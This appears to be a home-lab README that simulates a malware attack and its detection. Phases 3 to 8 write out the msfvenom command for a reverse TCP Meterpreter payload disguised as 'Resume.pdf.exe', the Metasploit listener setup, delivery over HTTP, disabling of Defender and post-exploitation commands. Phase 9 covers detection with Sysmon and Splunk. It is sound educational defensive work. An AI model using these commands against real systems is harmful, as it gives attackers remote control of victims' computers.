# Project – Basic Home Lab: Malware Analysis & Threat Detection

![Kali Linux](https://img.shields.io/badge/Kali%20Linux-Attacker%20Machine-557C94?style=flat&logo=kalilinux&logoColor=white)
![Windows](https://img.shields.io/badge/Windows%2010-Target%20Machine-0078D4?style=flat&logo=windows&logoColor=white)
![Metasploit](https://img.shields.io/badge/Metasploit-Exploitation%20Framework-E34234?style=flat)
![Splunk](https://img.shields.io/badge/Splunk-SIEM%20%7C%20Threat%20Detection-000000?style=flat&logo=splunk&logoColor=white)
![Status](https://img.shields.io/badge/Status-Completed-success)
![Domain](https://img.shields.io/badge/Domain-SOC%20%7C%20Malware%20Analysis%20%7C%20Threat%20Detection-blueviolet)

---

## Overview

This project builds a **basic home lab** to simulate a real-world malware attack and detection workflow. Using Oracle VirtualBox, a Kali Linux attacker machine and a Windows 10 target machine were networked together on a static IP subnet. A reverse TCP payload was crafted using `msfvenom`, delivered via a Python HTTP server, and executed on the Windows machine to establish a Meterpreter session. Sysmon and Splunk were used on the target machine to capture and investigate the attack using event logs and command-line telemetry.

> **Disclaimer:** All activity was performed in an isolated lab environment on virtual machines. No real systems were harmed. This project is for educational and portfolio purposes only.

---

## Lab Environment

| Component | Details |
|-----------|---------|
| Hypervisor | Oracle VirtualBox |
| Attacker Machine | Kali Linux |
| Target Machine | Windows 10 |
| Network Type | Internal Network (Static IPs) |
| Attacker IP | 192.168.20.11 |
| Target IP | 192.168.20.10 |
| Exploitation Framework | Metasploit (msfvenom + multi/handler) |
| Logging & Detection | Sysmon + Splunk Enterprise |

---

## Project Phases

---

### 🔧 Phase 1 – Network Setup (Static IP Configuration)

Both virtual machines were assigned static IP addresses on the same subnet to allow direct communication without a DHCP server or internet access.

**Windows Machine (Target):**
- Navigated to IPv4 Properties via Network Connections
- Selected "Use the following IP address"
- Set IP to `192.168.20.10` with subnet mask `255.255.255.0`

![Windows Static IP Configuration](Screenshot_7_-_Select_Use_The_Following_IP_Address_And_Input_192_168_20_10_Tab_For_And_Make_Sure_Subnet_is_255_255_255_0.png)
*Setting static IP on the Windows target machine*

- Verified the configuration using `ipconfig` in Command Prompt

![Windows ipconfig Verification](Screenshot_8_-_Verify_IP_Address_Is_Set_Correctly_In_Command_Prompt_ipconfig_command.png)
*ipconfig confirming IPv4 address is 192.168.20.10*

**Kali Machine (Attacker):**
- Opened network manager and navigated to IPv4 Settings
- Set method to **Manual** and added IP `192.168.20.11` with netmask `/24`

![Kali Static IP Configuration](Screenshot_11_-_Under_IPv4_Settings_Make_Sure_Manual_Is_Selected_And_Then_Add_In_IP_192_168_20_11_And_Leave_Net_Mask_As_24__.png)
*Configuring static IP on the Kali Linux attacker machine*

- Applied the change using `nmcli connection down` / `up` and confirmed with `ifconfig`

![Kali nmcli and ifconfig Verification](Screenshot_13_-_To_Confirmn_Static_Ip_Is_Updated_Run_commands_nmcli_connection_down_and_up_for_Wired_Connection_1_and_then_run_command_ifconfig.png)
*Restarting wired connection and verifying IP with ifconfig*

**Connectivity Test:**
- Pinged Kali from Windows to confirm bi-directional communication

![Ping Test from Windows to Kali](Screenshot_14_-_On_Windows_Machine_Ping_To_Confirm_There_Is_Connectivity_With_Kali_Machine.png)
*Successful ping from Windows (192.168.20.10) to Kali (192.168.20.11) — 4 packets sent, 0% loss*

---

### 🔍 Phase 2 – Reconnaissance (Nmap Port Scan)

From the Kali machine, an `nmap -A` scan was run against the Windows target to identify open ports and services.

![Nmap Scan Showing Port 3389 Open](Screenshot_23_-_Ran_nmap_command_again_and_now_it_shows_Port_3389_is_open.png)
*Nmap scan result showing port 3389 (RDP / Microsoft Terminal Services) open on the target*

> Port 3389 being open confirms Remote Desktop Protocol is active — a commonly targeted service in real-world attacks.

---

### 🛠 Phase 3 – Payload Creation (msfvenom)

A malicious Windows executable was crafted on the Kali machine using `msfvenom` to create a reverse TCP Meterpreter payload disguised as a PDF file.

**Payload type selection:**

![msfvenom Payload List](Screenshot_24_-_Type_In_msfvenom_-l_payloads_To_Build_Out_Malware_Using_A_Midinterpreter_Reverse_Shell.png)
*Running `msfvenom -l payloads` to review available payload options*

**Payload generation command:**

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp lhost=192.168.20.11 lport=4444 -f exe -o Resume.pdf.exe
```

![msfvenom Payload Generation Command](Screenshot_25_-_Type_In_This_msfvenom_command.png)
*Generating the reverse TCP payload targeting the Windows machine on port 4444*

The payload was saved as `Resume.pdf.exe` — a common social engineering filename designed to appear as a resume document.

---

### 📡 Phase 4 – Listener Setup (Metasploit multi/handler)

The Metasploit `multi/handler` module was configured on Kali to listen for an incoming connection once the payload is executed on the target.

```
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set lhost 192.168.20.11
set lport 4444
exploit
```

![Metasploit Multi/Handler Listener Active](Screenshot_34_-_Type_In_Exploit_To_Now_Listen_In_And_Wait_For_Our_Test_Machine_To_Execute_Our_Malware.png)
*Multi/handler started — reverse TCP listener active on 192.168.20.11:4444*

---

### 🌐 Phase 5 – Payload Delivery (Python HTTP Server)

A Python HTTP server was launched from the Kali Desktop directory to serve the malicious executable to the Windows machine.

```bash
python3 -m http.server 9999
```

![Python HTTP Server Running on Port 9999](Screenshot_36_-_Use_Python_To_Set_Up_The_HTTP_Server_At_A_Port_Not_In_Use__9999__Is_What_We_Used.png)
*HTTP server running and serving the payload directory on port 9999*

---

### ⚠️ Phase 6 – Disabling Windows Defender

To allow the payload to execute without interference in the lab environment, Windows Defender real-time protection was temporarily disabled on the target machine.

![Disabling Real-Time Protection in Windows Defender](Screenshot_39_-_Turn_Off_Real_Time_Protection.png)
*Real-time protection toggle in Windows Security — turned off for lab testing*

> In a real-world scenario, attackers often use obfuscation, packing, or LOLBins to evade AV. Disabling Defender here simulates a poorly secured endpoint.

---

### 💥 Phase 7 – Payload Execution

On the Windows machine, the browser was directed to `192.168.11:9999` to access the HTTP server directory. The `Resume.pdf.exe` file was downloaded and executed despite the SmartScreen warning.

![Running the Malicious Payload Despite SmartScreen Warning](Screenshot_42_-_Click_Run_Despite_The_Warning.png)
*SmartScreen warning displayed — clicked Run to simulate a user ignoring the warning*

---

### 🔗 Phase 8 – Meterpreter Session Established

Upon execution, the payload called back to the Kali listener and a Meterpreter session was successfully opened.

![Meterpreter Session Established on Kali](Screenshot_45_-_Established_Connection_With_Kali_Linux_Machine.png)
*Meterpreter session opened — attacker now has remote shell access to the Windows machine*

![Multi/Handler Showing Active Connection](Screenshot_47_-_Now_Shows_Connection_On_Multi_Handler.png)
*Metasploit multi/handler confirming the active Meterpreter session*

Post-exploitation commands were run from the Meterpreter shell to enumerate the target:

```
ipconfig
net user
net localgroup
```

![Post-Exploitation ipconfig from Meterpreter](Screenshot_51_-_Type_in_ipconfig.png)
*Running ipconfig through Meterpreter confirms control over the Windows target machine*

---

### 🔎 Phase 9 – Detection with Splunk & Sysmon

Sysmon was installed on the Windows target prior to the attack to capture process creation events (EventCode 1). Logs were forwarded to a Splunk instance for analysis.

**Splunk SPL Query Used:**
```spl
index=endpoint EventCode=1 "cmd.exe"
```

![Splunk Search Query for cmd.exe EventCode 1](Screenshot_58_-_Type_Search_And_Reporting_index_endpoint_EventCode_1_cmd_exe.png)
*Splunk returning 22 events matching cmd.exe process creation during the attack window*

**CommandLine Field Analysis:**

Clicking on the `CommandLine` field in Splunk revealed all commands executed during the attack, including post-exploitation activity run through the Meterpreter shell.

![Splunk CommandLine Field Values from Attack](Screenshot_59_-_Under_CommandLine_Field_Note_Commands_Entered_In_During_Attack.png)
*CommandLine values show attacker commands: ipconfig, net user, net localgroup, findstr -i sysmon, sc query sysmon64*

> The attacker commands visible in Sysmon logs confirm that Splunk successfully detected the post-exploitation activity. Notably, the attacker ran `sc query sysmon64` and `findstr -i sysmon` — indicating awareness of endpoint monitoring tools.

---

## Detection Summary

| Indicator | Details |
|-----------|---------|
| Process Created | `cmd.exe` spawned by `Resume.pdf.exe` |
| Suspicious Commands | `net user`, `net localgroup`, `ipconfig`, `findstr -i sysmon` |
| Attacker Recon | `sc query sysmon64` — attacker checked for Sysmon |
| Outbound Connection | Resume.pdf.exe → 192.168.20.11:4444 (Meterpreter reverse TCP) |
| Log Source | Sysmon EventCode 1 (Process Create) |
| SIEM | Splunk Enterprise (index=endpoint) |

---

## Skills Demonstrated

| Skill | How It Was Applied |
|-------|--------------------|
| Network Configuration | Assigned static IPs to two VMs and verified bi-directional connectivity |
| Reconnaissance | Ran `nmap -A` to identify open ports and services on the target |
| Payload Creation | Used `msfvenom` to craft a reverse TCP Meterpreter executable |
| Exploitation | Deployed Metasploit multi/handler and caught incoming reverse shell |
| Payload Delivery | Hosted malicious file on a Python HTTP server for download |
| Post-Exploitation | Enumerated users, groups, and network config via Meterpreter |
| Endpoint Logging | Installed Sysmon on the target to capture process creation telemetry |
| Threat Detection | Queried Splunk to identify attacker commands using EventCode 1 |
| Log Analysis | Used CommandLine field values to reconstruct the attack timeline |

---

## Lessons Learned

**Endpoint visibility is everything.** Without Sysmon installed prior to the attack, the cmd.exe spawns and post-exploitation commands would have been invisible in default Windows logs. Installing Sysmon with a proper configuration rule set is one of the highest-value defensive actions for a Windows endpoint.

**Attackers check for monitoring.** The presence of `sc query sysmon64` and `findstr -i sysmon` in the command logs shows that even in a basic attack scenario, an attacker will attempt to detect whether they are being watched. This reinforces the importance of not relying on a single tool and layering detections.

**Social engineering remains effective.** Disguising a payload as `Resume.pdf.exe` and relying on a user ignoring a SmartScreen warning reflects a real-world attack vector. User awareness training is a critical layer of defense that technical controls alone cannot replace.

**The attack chain is visible end-to-end in the logs.** From process creation to specific commands run, Sysmon + Splunk captured enough evidence to reconstruct the full attack timeline — demonstrating the value of centralized logging and SIEM in a SOC workflow.

---

## References

- [MYDFIR – Basic Home Lab Part 1](https://youtu.be/kku0fVfksrk?si=5G_tqmxMe0SFC-Kk)
- [MYDFIR – Basic Home Lab Part 2](https://youtu.be/5iafC6vj7kM?si=FP9JnEeTUbK7JFa9)
- [MYDFIR – Basic Home Lab Part 3](https://youtu.be/-8X7Ay4YCoA?si=nTe31eejy7FxfF6-)
- [Metasploit Documentation](https://docs.metasploit.com/)
- [Sysmon – Microsoft Sysinternals](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)
- [Splunk Documentation](https://docs.splunk.com/)
